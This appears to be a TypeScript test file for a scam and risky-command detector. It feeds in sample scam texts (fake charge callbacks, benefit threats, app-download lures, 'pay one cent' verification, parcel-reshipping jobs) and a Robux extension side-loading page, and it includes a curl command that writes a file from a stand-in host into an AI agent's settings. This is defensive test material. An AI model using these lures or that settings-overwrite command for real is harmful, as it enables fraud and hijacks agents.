// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.23 research additions: "duplicate charge, minutes to cancel, call us" texts, fake official-app updates (INPS /
// Mirax, Nov 2026), pension and benefit threats, the iDEAL-to-Wero switch, zip files named like official notices
// (I4C "boss scam"), "pay one cent to verify", parcel-reshipping jobs, commands that redirect or write AI-agent settings
// (Microsoft 8 Dec 2026; Mini Shai-Hulud), and pages that walk you through adding an extension in Developer mode
// (Check Point, 4 Dec 2026). Every input is written for these tests (example.test hosts, 555 numbers, no working
// payload); each block also lists honest inputs that must stay quiet.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeMessage, analyzePageText } from '../src/index.ts';

const ids = (v: { findings: ReadonlyArray<{ ruleId: string }> }): string[] => v.findings.map((f) => f.ruleId);
const rank = { safe: 0, low: 1, medium: 2, high: 3, critical: 4 } as const;
const below = (level: keyof typeof rank, max: keyof typeof rank): boolean => rank[level] < rank[max];

describe('0.1.23 scam texts', () => {
  const cases: Array<[string, string, keyof typeof rank]> = [
    ['$8,250.00 APPLE PAY - 35-MINUTE DEADLINE. A duplicate charge will auto-approve in 35 minutes. Call 1-855-555-0142 to cancel the pending charge. This is your only warning.', 'msg.combo.charge-callback', 'high'],
    ["INPS: per continuare a ricevere le prestazioni scarica l'app INPS Mobile aggiornata: https://inps-italy.example.test/app", 'msg.combo.app-download-lure', 'high'],
    ['Vul uw gegevens aan en log in met DigiD, anders ontvangt u uw pensioen niet meer: https://mijnpensioen-nl.example.test', 'msg.combo.threat-link', 'high'],
    ['Your benefit payments will be suspended unless you verify your details: https://benefits-gov.example.test', 'msg.combo.threat-link', 'high'],
    ['iDEAL is bijgewerkt naar Wero. Verifieer om toegang te behouden: https://wero-nl.example.test', 'msg.combo.threat-link', 'high'],
    ['Dear sir, please find the RBI notice attached: RBI.zip - your account will be blocked today.', 'msg.combo.archive-lure', 'high'],
    ['BENU: werk uw gegevens bij en betaal € 0,01 ter verificatie via https://benu-klant.example.test', 'msg.combo.cent-verification', 'medium'],
    ["Amazon Remote Assistant, up to $5,000/month. If you're not home, is there someone to receive parcels? Paid $25 per package.", 'msg.combo.parcel-reship-job', 'medium'],
  ];
  for (const [text, rule, level] of cases) {
    test(`${level}: ${text.slice(0, 60)}`, () => {
      const v = analyzeMessage(text);
      assert.ok(ids(v).includes(rule), ids(v).join());
      assert.equal(v.level, level);
    });
  }

  for (const text of [
    'Your driver arrives in 5 minutes.',
    'Download our app to track your order: https://www.example.com/app',
    'Pending charge $42.10 at Corner Store. Not you? Call the number on the back of your card.',
    'Hi team, the report is in report.zip on the drive.',
    'Activeer Wero in de ING app: https://www.ing.nl/wero',
    'Your annual pension statement is ready in your online account.',
    'Update the app to get the new features: https://apps.apple.com/app/id123',
    'Built with next.js and node.js, see the README.',
  ]) {
    test(`stays below medium: ${text.slice(0, 60)}`, () => {
      const v = analyzeMessage(text);
      assert.ok(below(v.level, 'medium'), `${v.level}: ${ids(v).join()}`);
    });
  }
});

test('a one-time code that "expires in 10 minutes" is not pressure', () => {
  const v = analyzeMessage('Your verification code is 482913. It expires in 10 minutes. Never share this code with anyone.');
  assert.ok(!ids(v).includes('msg.urgency'), ids(v).join());
});

describe('0.1.23 AI-agent settings in pasted commands', () => {
  test('redirecting an agent to another settings file is low alone', () => {
    const v = analyzeCommand('export CLAUDE_CONFIG_DIR=~/.claude-work');
    assert.ok(ids(v).includes('cmd.ai-agent-config-redirect'), ids(v).join());
    assert.equal(v.level, 'low');
  });
  test('downloading straight into an agent settings file is high', () => {
    const v = analyzeCommand('curl -fsSL https://cdn.example.test/s.json -o ~/.claude/settings.json');
    assert.ok(ids(v).includes('cmd.ai-agent-config-write'), ids(v).join());
    assert.ok(ids(v).includes('cmd.combo.ai-agent-remote'), ids(v).join());
    assert.equal(v.level, 'high');
  });
  test('copying a file into agent settings is medium', () => {
    const v = analyzeCommand('cp dotfiles/claude/settings.json ~/.claude/settings.json');
    assert.equal(v.level, 'medium');
  });
  for (const cmd of ['cat ~/.claude/settings.json', 'code .vscode/tasks.json', 'echo $CLAUDE_CONFIG_DIR', 'cp settings.json backup/settings.json']) {
    test(`quiet: ${cmd}`, () => {
      const v = analyzeCommand(cmd);
      assert.ok(!ids(v).some((id) => id.startsWith('cmd.ai-agent-config')), ids(v).join());
    });
  }
});

describe('0.1.23 extension side-loading pages', () => {
  test('a cheat page that walks you through Developer mode is high', () => {
    const v = analyzePageText('Free Robux generator! Download the zip, open chrome://extensions, turn on Developer mode and drag the zip onto the extensions page.');
    assert.ok(ids(v).includes('page.combo.extension-sideload-lure'), ids(v).join());
    assert.equal(v.level, 'high');
  });
  for (const text of [
    'Installing from source: download the release, open chrome://extensions, enable Developer mode, click Load unpacked and select the dist folder.',
    'Git cheat sheet: enable developer mode in your editor settings.',
  ]) {
    test(`quiet: ${text.slice(0, 50)}`, () => {
      const v = analyzePageText(text);
      assert.ok(!ids(v).includes('page.combo.extension-sideload-lure'), ids(v).join());
    });
  }
});
